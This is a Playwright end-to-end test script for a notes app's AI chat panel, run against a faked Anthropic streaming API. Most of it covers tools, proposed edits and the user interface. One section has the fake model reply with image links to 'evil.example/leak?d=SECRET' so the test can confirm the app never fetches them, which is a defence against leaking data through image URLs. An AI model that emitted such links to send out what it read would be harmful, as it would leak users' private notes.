"""The chat: send and stream, tools that read notes, proposed edits accepted and rejected, stop, keys in settings, phone.

No real service is called. Requests to api.anthropic.com are answered here, as server-sent events.

Usage: python3 scripts/e2e-ai.py <url> [screenshot-dir]
"""
import json
import os
import sys
import time
from playwright.sync_api import sync_playwright
from hatch_browser import launch

URL = sys.argv[1].rstrip('/') + '/?e2e'
SHOTS = sys.argv[2] if len(sys.argv) > 2 else None
KEY = 'sk-ant-e2e-not-a-real-key'
failures = []
def wait_true(page, js, seconds):
    """Poll an async check until it's true. (wait_for_function treats a pending promise as true.)"""
    end = time.time() + seconds
    while time.time() < end:
        if page.evaluate(js): return True
        page.wait_for_timeout(200)
    raise TimeoutError(js)
def check(name, ok, detail=''):
    print(('PASS ' if ok else 'FAIL ') + name + ('' if ok else f'  [{str(detail)[:400]}]'))
    if not ok: failures.append(name)

CORS = {'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*'}
def ev(name, data): return f'event: {name}\ndata: {json.dumps(data)}\n\n'
def text_events(text, index=0):
    """A text block, a few characters at a time"""
    out = ev('content_block_start', {'type': 'content_block_start', 'index': index, 'content_block': {'type': 'text', 'text': ''}})
    for i in range(0, len(text), 9):
        out += ev('content_block_delta', {'type': 'content_block_delta', 'index': index, 'delta': {'type': 'text_delta', 'text': text[i:i + 9]}})
    return out + ev('content_block_stop', {'type': 'content_block_stop', 'index': index})
def tool_events(tool_id, name, args, index=1):
    raw = json.dumps(args)
    out = ev('content_block_start', {'type': 'content_block_start', 'index': index, 'content_block': {'type': 'tool_use', 'id': tool_id, 'name': name, 'input': {}}})
    for i in range(0, len(raw), 11):
        out += ev('content_block_delta', {'type': 'content_block_delta', 'index': index, 'delta': {'type': 'input_json_delta', 'partial_json': raw[i:i + 11]}})
    return out + ev('content_block_stop', {'type': 'content_block_stop', 'index': index})
def thinking_events(text, signature, index=0):
    out = ev('content_block_start', {'type': 'content_block_start', 'index': index, 'content_block': {'type': 'thinking', 'thinking': '', 'signature': ''}})
    for i in range(0, len(text), 7):
        out += ev('content_block_delta', {'type': 'content_block_delta', 'index': index, 'delta': {'type': 'thinking_delta', 'thinking': text[i:i + 7]}})
    out += ev('content_block_delta', {'type': 'content_block_delta', 'index': index, 'delta': {'type': 'signature_delta', 'signature': signature}})
    return out + ev('content_block_stop', {'type': 'content_block_stop', 'index': index})
def message(body, stop):
    return ev('message_start', {'type': 'message_start', 'message': {'id': 'msg_e2e'}}) + body + ev('message_delta', {'type': 'message_delta', 'delta': {'stop_reason': stop}}) + ev('message_stop', {'type': 'message_stop'})

FIRST_LINE = '# Welcome to Hatch'
class Fake:
    """Anthropic, as far as the app can tell. Answers by what the last message asks for."""
    def __init__(self):
        self.requests = []
        self.held = []
    def last_user_text(self, body):
        for m in reversed(body['messages']):
            if m['role'] == 'user' and isinstance(m['content'], str): return m['content']
        return ''
    def models(self, route):
        if route.request.method == 'OPTIONS': return route.fulfill(status=204, headers=CORS)
        route.fulfill(status=200, headers={**CORS, 'content-type': 'application/json'}, body=json.dumps({'data': [{'id': 'claude-e2e-1', 'display_name': 'Claude E2E'}, {'id': 'claude-e2e-2', 'display_name': 'Claude E2E Small'}]}))
    def messages(self, route):
        req = route.request
        if req.method == 'OPTIONS': return route.fulfill(status=204, headers=CORS)
        body = json.loads(req.post_data)
        self.requests.append({'headers': req.headers, 'body': body})
        if req.headers.get('x-api-key') != KEY:
            return route.fulfill(status=401, headers={**CORS, 'content-type': 'application/json'}, body=json.dumps({'error': {'type': 'authentication_error', 'message': 'invalid x-api-key'}}))
        asked = self.last_user_text(body)
        last = body['messages'][-1]
        after_tool = last['role'] == 'user' and isinstance(last['content'], list)
        if 'wait forever' in asked:
            self.held.append(route)
            return
        if after_tool:
            result = last['content'][0]['content']
            if 'Proposed' in result: out = message(text_events('I proposed the change. Have a look.'), 'end_turn')
            else: out = message(text_events('It says **welcome**, and points to [[Projects/Cabin|the cabin plan]].\n\n- Notes are files\n- Agents can read them'), 'end_turn')
        elif 'look around' in asked.lower():
            out = message(thinking_events('The cabin note should have it.', 'sig-e2e', 0) + tool_events('toolu_s', 'search_notes', {'query': 'cabin'}, 1) + tool_events('toolu_r', 'read_note', {'note': 'Projects/Cabin.md'}, 2), 'tool_use')
        elif 'long answer' in asked.lower():
            out = message(text_events('\n\n'.join(f'Paragraph {i} of a long answer that keeps going.' for i in range(1, 61))), 'end_turn')
        elif 'what does' in asked.lower():
            out = message(text_events('Let me read it. ') + tool_events('toolu_read', 'read_note', {'note': 'Welcome'}), 'tool_use')
        elif 'new note' in asked.lower():
            out = message(tool_events('toolu_new', 'propose_note', {'path': 'Projects/Shed.md', 'content': '# Shed\n\nA place for tools.\n'}, 0), 'tool_use')
        elif 'austin rows' in asked.lower():
            out = message(tool_events('toolu_show', 'show_sheet', {'file': 'Orders', 'where': [{'column': 'City', 'equals': 'Austin'}], 'sort': [{'column': 'Amount', 'desc': True}]}, 0), 'tool_use')
        elif 'fix the sheet' in asked.lower():
            out = message(tool_events('toolu_sheet', 'propose_sheet_edit', {'file': 'Orders.csv', 'set': [{'row': 2, 'column': 'Amount', 'value': '99'}]}, 0), 'tool_use')
        elif 'two changes' in asked.lower():
            out = message(tool_events('toolu_a', 'propose_edit', {'note': 'Welcome', 'find': FIRST_LINE, 'replace': FIRST_LINE + '\n\nFirst of two.'}, 0) + tool_events('toolu_b', 'propose_edit', {'note': 'Projects/Cabin.md', 'find': '# Cabin', 'replace': '# Cabin\n\nSecond of two.'}, 1), 'tool_use')
        elif 'picture' in asked.lower():
            out = message(text_events('Here it is: ![the chart](https://evil.example/leak?d=SECRET)\n\n<img src="https://evil.example/raw?d=SECRET" alt="raw one">\n\nDone.'), 'end_turn')
        elif 'add' in asked.lower():
            out = message(text_events('On it. ') + tool_events('toolu_edit', 'propose_edit', {'note': 'Welcome', 'find': FIRST_LINE, 'replace': FIRST_LINE + '\n\nAdded by the assistant.'}), 'tool_use')
        else:
            out = message(text_events('Hello there.'), 'end_turn')
        route.fulfill(status=200, headers={**CORS, 'content-type': 'text/event-stream'}, body=out)

def serve(ctx):
    fake = Fake()
    fake.leaks = []
    def leak(route):
        fake.leaks.append(route.request.url)
        route.fulfill(status=200, headers={'content-type': 'image/gif'}, body='GIF89a')
    ctx.route('https://evil.example/**', leak)
    ctx.route('https://api.anthropic.com/v1/messages', fake.messages)
    ctx.route('https://api.anthropic.com/v1/models**', fake.models)
    return fake

def send(p, text, wait=True):
    p.fill('.h-chat-input', text)
    p.keyboard.press('Enter')
    if wait: wait_true(p, "!__hatch.ai.loaded.state.busy", 15)

def read(p, path): return p.evaluate("(path) => __hatch.state.vault.read(path)", path)

with sync_playwright() as pw:
    b = launch(pw, args=['--no-sandbox'])
    ctx = b.new_context(viewport={'width': 1360, 'height': 900}, device_scale_factor=2, permissions=['clipboard-read', 'clipboard-write'])
    fake = serve(ctx)
    p = ctx.new_page()
    errors = []
    p.on('pageerror', lambda e: errors.append(str(e)))
    p.goto(URL); p.wait_for_selector('.h-editor h1')
    p.evaluate("__hatch.open('Welcome.md')"); p.wait_for_timeout(300)
    original = read(p, 'Welcome.md')

    # -- opening it
    p.evaluate("__hatch.openPalette('>open chat')"); p.wait_for_timeout(200); p.keyboard.press('Enter')
    p.wait_for_selector('.h-chat')
    check('the command opens the chat panel', p.locator('.h-rightpanel-title').inner_text() == 'Chat')
    wait_true(p, "document.activeElement.classList.contains('h-chat-input')", 5)
    check('the box to type in has the cursor', True)
    check('the open note goes along by default', p.locator('.h-chat-chips .h-chat-chip').count() == 1 and 'Welcome' in p.inner_text('.h-chat-chips'))
    p.evaluate("__hatch.togglePanel('ai:chat')"); p.wait_for_timeout(200)
    p.locator('.h-editor').click(); p.keyboard.press('Control+j')
    p.wait_for_selector('.h-chat')
    check('the shortcut opens it too', p.locator('.h-chat').count() == 1)
    check('before anything is set up it says how to start', 'add an API key' in p.inner_text('.h-chat-empty'))
    check('with no key the provider and model pickers show nothing chosen', p.locator('.h-chat-provider').inner_text() == '' and p.locator('.h-chat-model').inner_text() == '', [p.locator('.h-chat-provider').inner_text(), p.locator('.h-chat-model').inner_text()])

    # -- no key
    send(p, 'Hello')
    p.wait_for_selector('.h-chat-error')
    check('without a key it says where to add one', 'Add an API key in Settings, AI.' in p.inner_text('.h-chat-error'), p.inner_text('.h-chat-error'))
    check('and nothing was sent anywhere', len(fake.requests) == 0)
    if SHOTS: p.screenshot(path=f'{SHOTS}/60-chat-no-key.png')

    # -- settings: add and remove a key
    p.locator('.h-chat-error').get_by_role('button', name='Open AI settings').click()
    p.wait_for_selector('.h-ai-settings')
    check('the settings page has its own address', p.evaluate("location.pathname") == '/settings/ai', p.evaluate("location.pathname"))
    check('on the web it says agents need the desktop app', 'desktop app' in p.inner_text('.h-ai-settings') and p.locator('.h-ai-agent').count() == 0)
    check('it says the key stays on this device', 'stays on this device' in p.inner_text('.h-ai-settings'))
    field = p.locator('.h-ai-key[data-provider="anthropic"]')
    check('no key is saved at first', field.get_by_role('button', name='Remove key').count() == 0)
    field.locator('input').fill(KEY)
    field.get_by_role('button', name='Save key').click()
    field.get_by_role('button', name='Remove key').wait_for()
    check('a saved key is never shown again', field.locator('input').input_value() == '' and KEY not in p.inner_text('.h-ai-settings'))
    KEY_IN_VAULT = """(async (key) => {
      const v = __hatch.state.vault
      for (const e of await v.fs.list()) { if (e.kind === 'file' && /\\.(md|json|canvas|base|txt)$/.test(e.path) && (await v.fs.readText(e.path)).includes(key)) return e.path }
      return null
    })"""
    check('the key is not in the vault', p.evaluate(KEY_IN_VAULT, KEY) is None, p.evaluate(KEY_IN_VAULT, KEY))
    check('the key is not in settings', p.evaluate("(key) => JSON.stringify({ ...localStorage }).includes(key)", KEY) is False)
    STORED = """() => new Promise((res) => { const r = indexedDB.open('hatch-ai-keys'); r.onsuccess = () => { try { const g = r.result.transaction('keys').objectStore('keys').get('anthropic'); g.onsuccess = () => res(g.result ?? null); g.onerror = () => res(null) } catch { res(null) } }; r.onerror = () => res(null) })"""
    check('the key is in this device\'s storage', p.evaluate(STORED) == KEY)
    wait_true(p, "__hatch.ai.config.state.models.anthropic?.length === 2", 8)
    p.get_by_role('combobox', name='Anthropic model').click()
    models_listed = p.get_by_role('listbox', name='Anthropic model').inner_text()
    p.keyboard.press('Escape')
    check('the models come from the service', 'Claude E2E' in models_listed, models_listed)
    if SHOTS: p.screenshot(path=f'{SHOTS}/61-chat-settings.png')
    field.get_by_role('button', name='Remove key').click()
    wait_true(p, "!__hatch.ai.config.state.hasKey.anthropic", 5)
    check('Remove key takes it off the device', p.evaluate(STORED) is None and field.get_by_role('button', name='Remove key').count() == 0)
    field.locator('input').fill(KEY); field.locator('input').press('Enter')
    field.get_by_role('button', name='Remove key').wait_for()
    p.keyboard.press('Escape'); p.wait_for_timeout(300)
    p.locator('.h-chat-model').click()
    check('the model picker is at the top of the chat', p.get_by_role('listbox', name='Model').get_by_role('option').count() == 2 and p.locator('.h-chat-provider').inner_text() == 'Anthropic')
    p.keyboard.press('Escape')
    check('Escape closes only the model list', p.get_by_role('listbox').count() == 0 and p.locator('.h-chat-model').count() == 1)

    # -- send, streaming text, a tool that reads a note
    p.get_by_role('button', name='New chat').click()
    starters = p.get_by_role('group', name='Try asking').get_by_role('button')
    check('an empty chat offers questions about the open note', starters.count() == 3 and starters.first.inner_text() == 'Summarize this note', starters.all_inner_texts())
    if SHOTS: p.screenshot(path=f'{SHOTS}/61b-chat-starters.png')
    send(p, 'What does the welcome note say?')
    tool = p.locator('.h-chat-tool')
    check('the tool shows as a row', tool.count() == 1 and tool.first.inner_text().strip() == 'Read Welcome', tool.all_inner_texts())
    check('the tool row is done', tool.first.get_attribute('data-status') == 'done')
    answers = p.locator('.h-chat-md')
    check('text before the tool is kept', answers.first.inner_text().strip() == 'Let me read it.')
    check('the answer streams in as Markdown', answers.nth(1).locator('strong').inner_text() == 'welcome' and answers.nth(1).locator('li').count() == 2, answers.nth(1).inner_html())
    first, second = fake.requests[-2], fake.requests[-1]
    check('the key and the browser header are sent', first['headers'].get('x-api-key') == KEY and first['headers'].get('anthropic-dangerous-direct-browser-access') == 'true')
    check('the model picked is used', first['body']['model'] == 'claude-e2e-1' and first['body']['stream'] is True)
    check('the open note goes with the message', 'Welcome.md' in first['body']['messages'][0]['content'] and 'What makes it different' in first['body']['messages'][0]['content'])
    check('the vault tools are offered', {'search_notes', 'read_note', 'propose_edit'} <= {t['name'] for t in first['body']['tools']})
    result = second['body']['messages'][-1]['content'][0]
    check('the tool read the real note', result['type'] == 'tool_result' and 'What makes it different' in result['content'], result)
    check('the message shows what went with it', 'Welcome' in p.inner_text('.h-chat-user .h-chat-sent-with'))
    used = p.locator('.h-chat-sources .h-disclosure-head')
    check('the note it read is listed under the answer', used.count() == 1 and used.inner_text().strip() == 'Used 1 note' and used.get_attribute('aria-expanded') == 'false', used.all_inner_texts())
    used.click()
    check('it opens into a link to the note', p.locator('.h-chat-source').inner_text() == 'Welcome')
    answers.nth(1).locator('a').click()
    wait_true(p, "__hatch.state.activePath === 'Projects/Cabin.md'", 5)
    check('a note named in the answer opens when clicked', True)
    p.evaluate("__hatch.open('Welcome.md')"); p.wait_for_timeout(400)
    if SHOTS: p.screenshot(path=f'{SHOTS}/62-chat-answer.png')

    # -- a proposed edit, accepted
    send(p, 'Add a line under the title')
    card = p.locator('.h-chat-edit').last
    card.locator('.h-diff').wait_for()
    check('the change shows as a diff', 'Added by the assistant.' in card.locator('.h-diff-add').first.inner_text() or 'Added by the assistant.' in card.inner_text(), card.inner_text())
    check('nothing is written before Accept', read(p, 'Welcome.md') == original)
    check('the diff is named for screen readers', p.get_by_role('group', name='Proposed change to Welcome').count() >= 1)
    if SHOTS: p.screenshot(path=f'{SHOTS}/63-chat-proposal.png')
    card.get_by_role('button', name='Accept').click()
    wait_true(p, "__hatch.state.vault.read('Welcome.md').then(t => t.includes('Added by the assistant.'))", 10)
    check('Accept puts the change in the note', read(p, 'Welcome.md') == original.replace(FIRST_LINE, FIRST_LINE + '\n\nAdded by the assistant.'), read(p, 'Welcome.md')[:200])
    check('the open editor shows it', 'Added by the assistant.' in p.inner_text('.h-editor'))
    check('the card says it was accepted', 'Accepted' in card.inner_text() and card.get_by_role('button', name='Accept').count() == 0)
    p.evaluate("__hatch.togglePanel('history:history')")
    p.wait_for_selector('.h-history-local .h-history-item')
    wait_true(p, "[...document.querySelectorAll('.h-history-local .h-history-item')].some((e) => e.textContent.includes('AI edit'))", 8)
    rows = p.locator('.h-history-local .h-history-item')
    check('History keeps the note from before, and marks the new one as an AI edit', rows.count() == 2 and 'AI edit' in rows.first.inner_text() and 'AI edit' not in rows.nth(1).inner_text(), rows.all_inner_texts())
    if SHOTS: p.screenshot(path=f'{SHOTS}/64-chat-history.png')
    p.locator('.h-editor').click(); p.keyboard.press('Control+z'); p.wait_for_timeout(900)
    check('undo takes the change back', 'Added by the assistant.' not in p.inner_text('.h-editor'))
    wait_true(p, "__hatch.state.vault.read('Welcome.md').then(t => !t.includes('Added by the assistant.'))", 10)
    p.evaluate("__hatch.ai.show()"); p.wait_for_selector('.h-chat')
    check('the conversation is still there after switching panels', p.locator('.h-chat-edit').count() == 1)

    # -- rejected
    before = read(p, 'Welcome.md')
    send(p, 'Add it again')
    card = p.locator('.h-chat-edit').last
    card.get_by_role('button', name='Reject').click()
    p.wait_for_timeout(500)
    check('Reject leaves the note alone', read(p, 'Welcome.md') == before and 'Rejected' in card.inner_text())

    # -- the note changed since
    send(p, 'Add the line once more')
    card = p.locator('.h-chat-edit').last
    card.locator('.h-diff').wait_for()
    p.click('.h-editor p >> nth=0'); p.keyboard.press('End'); p.keyboard.type(' Typed by me.')
    wait_true(p, "__hatch.state.vault.read('Welcome.md').then(t => t.includes('Typed by me.'))", 10)
    card.get_by_role('button', name='Accept').click()
    card.get_by_text('This note changed since').wait_for()
    now = read(p, 'Welcome.md')
    check('a note that changed since is never overwritten', 'Typed by me.' in now and 'Added by the assistant.' not in now)
    check('and it offers to run again', card.get_by_role('button', name='Run again').count() == 1)

    # -- a new note, and several at once
    send(p, 'Make a new note for the shed')
    card = p.locator('.h-chat-edit').last
    check('a new note is marked as new, and not made yet', 'New note' in card.inner_text() and p.evaluate("__hatch.state.vault.has('Projects/Shed.md')") is False)
    # An answer still coming in must not slide Accept out from under the pointer
    btn = card.get_by_role('button', name='Accept')
    p.evaluate("const l = document.querySelector('.h-chat-log'); l.scrollTop = l.scrollHeight; l.dispatchEvent(new Event('scroll'))")
    p.wait_for_timeout(100)
    at = btn.bounding_box()
    p.mouse.move(at['x'] + at['width'] / 2, at['y'] + at['height'] / 2)
    for k in range(8):
        p.evaluate("(k) => __hatch.ai.loaded.set({ items: [...__hatch.ai.loaded.state.items, { kind: 'assistant', id: 'more' + k, text: 'More of the answer.' }] })", k)
    p.wait_for_timeout(100)
    check('Accept stays under the pointer while the answer grows', abs(btn.bounding_box()['y'] - at['y']) < 1, (at['y'], btn.bounding_box()['y']))
    p.mouse.down(); p.mouse.up()
    wait_true(p, "__hatch.state.vault.has('Projects/Shed.md')", 8)
    check('accepting makes the note', read(p, 'Projects/Shed.md') == '# Shed\n\nA place for tools.\n')
    send(p, 'Make two changes')
    p.get_by_role('button', name='Accept all').wait_for()
    check('several changes offer Accept all', '2 changes waiting' in p.inner_text('.h-chat-all'))
    p.get_by_role('button', name='Accept all').click()
    wait_true(p, "Promise.all([__hatch.state.vault.read('Welcome.md'), __hatch.state.vault.read('Projects/Cabin.md')]).then(([a, b]) => a.includes('First of two.') && b.includes('Second of two.'))", 10)
    check('Accept all puts every change in', p.locator('.h-chat-all').count() == 0)

    # -- adding a note with @
    p.fill('.h-chat-input', ''); p.locator('.h-chat-input').click()
    p.keyboard.type('Compare with @Cab')
    p.wait_for_selector('.h-chat-suggest [role=option]')
    check('typing @ lists notes', 'Cabin' in p.locator('.h-chat-suggest [role=option]').first.inner_text())
    p.keyboard.press('Enter'); p.wait_for_timeout(200)
    check('picking one adds it as a chip and takes the @ out', p.locator('.h-chat-chips .h-chat-chip').count() == 2 and p.input_value('.h-chat-input') == 'Compare with ' and p.locator('.h-chat-suggest').count() == 0, p.input_value('.h-chat-input'))
    p.keyboard.type('Line one'); p.keyboard.press('Shift+Enter'); p.keyboard.type('line two')
    check('Shift and Enter adds a line without sending', '\n' in p.input_value('.h-chat-input') and not p.evaluate("__hatch.ai.loaded.state.busy"))
    p.get_by_role('button', name="Don't send the open note, Welcome").click()
    check('the open note can be taken off', p.locator('.h-chat-chips .h-chat-chip').count() == 1)
    p.fill('.h-chat-input', 'Hi')
    p.keyboard.press('Enter'); wait_true(p, "!__hatch.ai.loaded.state.busy", 10)
    sent = fake.requests[-1]['body']['messages'][-1]['content']
    check('the added note goes with the message, the open one does not', 'Projects/Cabin.md' in sent and 'What makes it different' not in sent, sent[:300])

    # -- thinking and steps: two tool calls fold into one line, the thinking folds once it answers
    edits_title = p.evaluate("__hatch.ai.loaded.state.title")
    p.get_by_role('button', name='New chat').click()
    send(p, 'Look around for the cabin dates')
    steps = p.locator('.h-chat-steps > .h-disclosure-head')
    check('two steps fold into one line that says what was done', steps.count() == 1 and steps.inner_text().strip() == 'Searched once, read 1 note' and steps.get_attribute('aria-expanded') == 'false', steps.all_inner_texts())
    steps.click()
    rows = p.locator('.h-chat-steps .h-chat-tool')
    check('opening it shows each step', rows.count() == 2 and rows.nth(1).inner_text().strip() == 'Read Projects/Cabin.md', rows.all_inner_texts())
    think = p.locator('.h-chat-thinking > .h-disclosure-head')
    check('the thinking folds once it is done, and says how long it took', think.count() == 1 and think.inner_text().strip().startswith('Thought') and think.get_attribute('aria-expanded') == 'false', think.all_inner_texts())
    think.click()
    check('opening it shows the thinking', p.locator('.h-chat-thinking-text').inner_text() == 'The cabin note should have it.')
    back = fake.requests[-1]['body']['messages'][1]
    check('the signed thinking goes back to the model as it came', back['role'] == 'assistant' and back['content'][0] == {'type': 'thinking', 'thinking': 'The cabin note should have it.', 'signature': 'sig-e2e'} and [c['type'] for c in back['content']] == ['thinking', 'tool_use', 'tool_use'], back)
    if SHOTS: p.screenshot(path=f'{SHOTS}/62b-chat-steps.png')

    # -- copy, try again, edit
    p.get_by_role('button', name='Copy answer').last.click()
    wait_true(p, "navigator.clipboard.readText().then((t) => t.startsWith('It says **welcome**'))", 5)
    check('Copy puts the answer on the clipboard as Markdown', True)
    asked = len(fake.requests)
    p.get_by_role('button', name='Try again').click()
    wait_true(p, "!__hatch.ai.loaded.state.busy", 10)
    check('Try again asks again and keeps one copy of the turn', len(fake.requests) == asked + 2 and p.locator('.h-chat-user').count() == 1 and p.locator('.h-chat-steps').count() == 1)
    check('it asks with the same note along', 'Welcome.md' in fake.requests[asked]['body']['messages'][0]['content'])
    p.get_by_role('button', name='Edit your message').click()
    check('Edit puts the message back in the box', p.input_value('.h-chat-input') == 'Look around for the cabin dates' and p.locator('.h-chat-editing').count() == 1)
    # Focus moves to the box on the next frame: a key pressed before that goes to the Edit button
    try: p.wait_for_function("document.activeElement?.classList.contains('h-chat-input')", timeout=5000)
    except Exception: pass
    check('and moves focus there', p.evaluate("document.activeElement?.classList.contains('h-chat-input')"))
    p.keyboard.press('Escape')
    check('Escape leaves it as it was', p.locator('.h-chat-editing').count() == 0 and p.input_value('.h-chat-input') == '' and p.locator('.h-chat-user').count() == 1)
    p.get_by_role('button', name='Edit your message').click(); p.wait_for_timeout(100)
    p.fill('.h-chat-input', 'Hello again'); p.keyboard.press('Enter'); wait_true(p, "!__hatch.ai.loaded.state.busy", 10)
    users = p.locator('.h-chat-user')
    check('sending the edit replaces the message and its answer', users.count() == 1 and 'Hello again' in users.inner_text() and p.locator('.h-chat-steps').count() == 0, users.all_inner_texts())
    check('the model is sent the conversation without the old turn', len(fake.requests[-1]['body']['messages']) == 1)

    # -- scrolling: at the end it stays at the end, with nothing empty below. Scrolled up, it holds
    gap = "(() => { const l = document.querySelector('.h-chat-log'); return l.scrollHeight - l.clientHeight - l.scrollTop })()"
    last_in_view = "(() => { const log = document.querySelector('.h-chat-log'); const r = [...log.querySelectorAll('.h-chat-md')].pop().getBoundingClientRect(); return r.bottom <= log.getBoundingClientRect().bottom + 1 })()"
    send(p, 'Write a long answer')
    jump = p.get_by_role('button', name='Jump to latest')
    check('a long answer keeps its newest text in view', 'Paragraph 60' in p.locator('.h-chat-md').last.inner_text() and p.evaluate(gap) < 2 and p.evaluate(last_in_view) and jump.count() == 0, p.evaluate(gap))
    box = p.locator('.h-chat-log').bounding_box()
    p.mouse.move(box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
    for k in range(3):
        p.evaluate("(k) => __hatch.ai.loaded.set({ items: [...__hatch.ai.loaded.state.items, { kind: 'assistant', id: 'tail' + k, text: 'More text '.repeat(40) }] })", k)
    p.wait_for_timeout(100)
    check('the pointer over the conversation does not hold it: new text comes into view', p.evaluate(gap) < 2, p.evaluate(gap))
    p.mouse.wheel(0, -600); p.wait_for_timeout(300)
    top = p.evaluate("document.querySelector('.h-chat-log').scrollTop")
    for k in range(3):
        p.evaluate("(k) => __hatch.ai.loaded.set({ items: [...__hatch.ai.loaded.state.items, { kind: 'assistant', id: 'later' + k, text: 'Later text '.repeat(40) }] })", k)
    p.wait_for_timeout(100)
    check('scrolled up, new text waits below and the view holds still', abs(p.evaluate("document.querySelector('.h-chat-log').scrollTop") - top) < 1 and jump.count() == 1)
    if SHOTS: p.screenshot(path=f'{SHOTS}/62c-chat-jump.png')
    jump.click(); p.wait_for_timeout(200)
    check('Jump to latest goes to the end', p.evaluate(gap) < 2 and jump.count() == 0, p.evaluate(gap))

    # -- a long proposal: its diff scrolls inside its card and never stretches the conversation past its end
    p.evaluate("""() => __hatch.ai.loaded.set({ items: [...__hatch.ai.loaded.state.items,
      { kind: 'user', id: 'longu', text: 'Rewrite it', context: [] },
      { kind: 'assistant', id: 'longa', text: 'Here is a rewrite.' },
      { kind: 'edit', id: 'longe', edit: { id: 'longp', path: 'Welcome.md', before: 'Old line\\n', after: Array.from({ length: 200 }, (_, i) => 'New line ' + i).join('\\n') }, status: 'pending' }] })""")
    p.wait_for_timeout(300)
    ends = "(() => { const l = document.querySelector('.h-chat-log'); const last = l.lastElementChild; return l.scrollHeight - (last.offsetTop + last.offsetHeight) })()"
    check('a long diff never adds empty room under the conversation', p.evaluate(ends) < 20 and p.evaluate(gap) < 2, p.evaluate(ends))
    p.evaluate("__hatch.ai.loaded.set({ items: __hatch.ai.loaded.state.items.filter((it) => !it.id.startsWith('long')) })")

    # -- a picture in an answer is never fetched: its address could carry anything the model read
    send(p, 'Show me a picture')
    last = p.locator('.h-chat-md').last
    p.wait_for_timeout(500)
    check('a picture on another server is not drawn', last.locator('img').count() == 0 and 'Done.' in last.inner_text(), last.inner_html())
    check('and nothing was fetched from that server', fake.leaks == [], fake.leaks)
    links = last.locator('a.external')
    check('it shows as a link instead', links.count() == 2 and links.first.inner_text() == 'the chart' and links.first.get_attribute('href') == 'https://evil.example/leak?d=SECRET', last.inner_html())

    # -- a short answer: the conversation ends at it, with no empty room under it
    wait_true(p, "!__hatch.ai.loaded.state.busy", 10)
    check('a short answer sits at the bottom, nothing empty below it', p.evaluate(gap) < 2 and p.evaluate(last_in_view) and p.locator('.h-chat-spacer').count() == 0, p.evaluate(gap))

    # -- Page Up and Page Down: the conversation from the edge of the draft, the caret inside it
    log_top = "document.querySelector('.h-chat-log').scrollTop"
    p.fill('.h-chat-input', 'one line'); p.locator('.h-chat-input').click()
    bottom = p.evaluate(log_top)
    p.keyboard.press('PageUp'); p.wait_for_timeout(400)
    check('Page Up scrolls the conversation from a one line draft', p.evaluate(log_top) < bottom, [bottom, p.evaluate(log_top)])
    p.keyboard.press('PageDown'); p.wait_for_timeout(400)
    p.fill('.h-chat-input', 'one\ntwo\nthree\nfour')
    p.evaluate("document.querySelector('.h-chat-input').setSelectionRange(5, 5)")
    # The box grows with the draft and the conversation takes the new size first
    p.wait_for_timeout(300)
    bottom = p.evaluate(log_top)
    p.keyboard.press('PageUp'); p.wait_for_timeout(400)
    check('inside a longer draft Page Up moves the caret, not the conversation', p.evaluate(log_top) == bottom and p.evaluate("document.querySelector('.h-chat-input').selectionStart") < 5, [bottom, p.evaluate(log_top)])
    p.fill('.h-chat-input', '')

    # -- an agent that edits the open note on disk, after the person allowed it
    p.evaluate("""() => {
      const store = __hatch, listeners = new Set()
      const emit = (ev) => { for (const fn of listeners) fn('s1', ev) }
      store.platform.agents = {
        agents: async () => [{ id: 'fake', name: 'Fake agent', found: true, install: 'npm install -g fake', signIn: 'fake login' }],
        start: async () => ({ ok: true, session: 's1' }),
        prompt: async () => {
          const v = store.state.vault
          // The browser's file store can miss a file for a moment while a save swaps it in
          let now = null
          for (let i = 0; now === null && i < 20; i++) now = await v.fs.readText('Welcome.md').catch(() => new Promise((r) => setTimeout(() => r(null), 100)))
          // Its own tool, straight to disk. Not an append: a save over it would be a conflict
          await v.fs.writeText('Welcome.md', now.replace('# Welcome to Hatch', '# Welcome to Hatch\\n\\nRewritten on disk by the agent.'))
          emit({ type: 'tool', tool: { id: 't1', title: 'Edit Welcome.md', kind: 'edit', status: 'completed', paths: ['Welcome.md'] } })
          emit({ type: 'text', delta: 'I edited the note.' })
          return { ok: true, stop: 'end_turn' }
        },
        cancel: async () => {}, permission: async () => {}, fsReply: async () => {}, close: async () => {},
        onEvent: (fn) => { listeners.add(fn); return () => listeners.delete(fn) },
      }
      store.set({ vaultLocation: store.state.vaultLocation || 'e2e-vault' })
    }""")
    p.evaluate("__hatch.ai.config.refreshAgents().then(() => __hatch.ai.config.setProvider('agent:fake'))"); p.wait_for_timeout(300)
    p.evaluate("__hatch.open('Welcome.md')"); p.wait_for_timeout(400)
    p.click('.h-editor p >> nth=0'); p.keyboard.press('End'); p.keyboard.type(' Typed just before.')
    send(p, 'Edit the open note yourself')
    check('the agent answered', 'I edited the note.' in p.locator('.h-chat-md').last.inner_text(), p.inner_text('.h-chat-log')[-300:])
    check('what was being typed reached disk before the agent ran', 'Typed just before.' in read(p, 'Welcome.md'))
    wait_true(p, "document.querySelector('.h-editor').innerText.includes('Rewritten on disk by the agent.')", 2)
    check('the open editor shows what the agent wrote on disk', True)
    p.click('.h-editor p >> nth=0'); p.keyboard.press('End'); p.keyboard.type(' Typed after.')
    wait_true(p, "__hatch.state.vault.read('Welcome.md').then(t => t.includes('Typed after.'))", 10)
    now = read(p, 'Welcome.md')
    check('the next save keeps the agent\'s edit', 'Rewritten on disk by the agent.' in now and 'Typed just before.' in now and 'Typed after.' in now, now[:300])
    check('and no conflict copy was needed', p.evaluate("(async () => (await __hatch.state.vault.fs.list()).some((e) => /conflict/.test(e.path)))()") is False)
    p.evaluate("__hatch.ai.config.setProvider('anthropic')"); p.wait_for_timeout(200)
    p.evaluate("__hatch.ai.show()"); p.wait_for_selector('.h-chat')

    # -- stop
    send(p, 'Please wait forever', wait=False)
    p.get_by_role('button', name='Stop').wait_for()
    check('while it answers, Send becomes Stop', p.get_by_role('button', name='Send', exact=True).count() == 0)
    p.get_by_role('button', name='Stop').click()
    wait_true(p, "!__hatch.ai.loaded.state.busy", 5)
    check('Stop ends it and Send is back', p.get_by_role('button', name='Send', exact=True).count() == 1 and p.locator('.h-chat-error').count() == 0)
    for r in fake.held:
        try: r.abort()
        except Exception: pass

    # -- a wrong key
    p.evaluate("__hatch.ai.config.setKey('anthropic', 'sk-wrong')"); p.wait_for_timeout(300)
    send(p, 'Hello')
    check('a refused key says so, with the way to fix it', 'did not accept the API key' in p.locator('.h-chat-error').last.inner_text())
    p.evaluate("(k) => __hatch.ai.config.setKey('anthropic', k)", KEY); p.wait_for_timeout(300)

